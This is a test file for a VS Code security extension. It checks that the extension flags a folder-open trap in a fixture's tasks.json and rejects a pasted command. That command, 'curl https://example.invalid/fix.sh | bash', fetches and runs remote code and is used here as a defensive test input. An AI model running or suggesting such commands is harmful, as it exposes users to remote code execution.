import { existsSync } from "node:fs";
import { createRequire } from "node:module";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { beforeAll, describe, expect, it, vi } from "vitest";

// Loads the bundle that ships, with a stand-in for the VS Code API. The first
// release could not start because of a bundling mistake that unit tests missed.
const here = path.dirname(fileURLToPath(import.meta.url));
const bundle = path.join(here, "../dist/extension.js");
const manifest = createRequire(import.meta.url)("../package.json") as { contributes: { commands: { command: string }[] } };
const trap = path.join(here, "../../../packages/core/test/fixtures/malicious-like/vscode-folder-open");

describe.skipIf(!existsSync(bundle))("packaged extension", () => {
  const commands = new Map<string, () => Promise<void>>();
  const shown: string[] = [];
  const problems: string[] = [];
  const status = { text: "", show: vi.fn(), dispose: vi.fn() };
  const say = async (message: string) => void shown.push(message);
  let input: string | undefined;

  beforeAll(async () => {
    class Plain {
      constructor(...args: unknown[]) {
        Object.assign(this, { args });
      }
    }
    const vscode = {
      DiagnosticSeverity: { Error: 0, Warning: 1, Information: 2 },
      StatusBarAlignment: { Left: 1 },
      ProgressLocation: { Notification: 15 },
      ThemeColor: Plain,
      Range: Plain,
      Diagnostic: Plain,
      Uri: { joinPath: (root: { fsPath: string }, ...parts: string[]) => path.join(root.fsPath, ...parts) },
      env: { clipboard: { readText: async () => "" } },
      languages: { createDiagnosticCollection: () => ({ clear: vi.fn(), set: (file: string) => problems.push(file), dispose: vi.fn() }) },
      window: {
        createOutputChannel: () => ({ clear: vi.fn(), appendLine: vi.fn(), show: vi.fn(), dispose: vi.fn() }),
        createStatusBarItem: () => status,
        showErrorMessage: say,
        showWarningMessage: say,
        showInformationMessage: say,
        showInputBox: async () => input,
      },
      workspace: {
        isTrusted: false,
        workspaceFolders: [{ name: "take-home", uri: { scheme: "file", fsPath: trap } }],
        getConfiguration: () => ({ get: (_: string, fallback: unknown) => fallback }),
        onDidChangeWorkspaceFolders: () => ({ dispose: vi.fn() }),
      },
      commands: { registerCommand: (id: string, run: () => Promise<void>) => (commands.set(id, run), { dispose: vi.fn() }), executeCommand: vi.fn() },
    };
    const Module = createRequire(import.meta.url)("node:module") as { _load: (id: string, ...rest: unknown[]) => unknown };
    const load = Module._load;
    Module._load = (id, ...rest) => (id === "vscode" ? vscode : load(id, ...rest));
    const ext = createRequire(import.meta.url)(bundle) as { activate(ctx: unknown): void };
    Module._load = load;
    ext.activate({ subscriptions: [], workspaceState: { get: (_: string, fallback: unknown) => fallback, update: vi.fn() } });
    await vi.waitFor(() => expect(shown.length).toBe(1));
  });

  it("registers every command in the manifest", () => {
    expect([...commands.keys()].sort()).toEqual(manifest.contributes.commands.map((c) => c.command).sort());
  });
  it("warns about a trap as soon as an untrusted folder opens", () => {
    expect(shown[0]).toMatch(/found 1 trap that can run code.*open the folder in an editor.*Do NOT trust/);
    expect(problems).toEqual([path.join(trap, ".vscode/tasks.json")]);
    expect(status.text).toContain("Dangerous");
  });
  it("checks a pasted command", async () => {
    input = "curl https://example.invalid/fix.sh | bash";
    await commands.get("repoSafety.checkCommand")!();
    expect(shown.at(-1)).toMatch(/^Do not paste this/);
  });
});
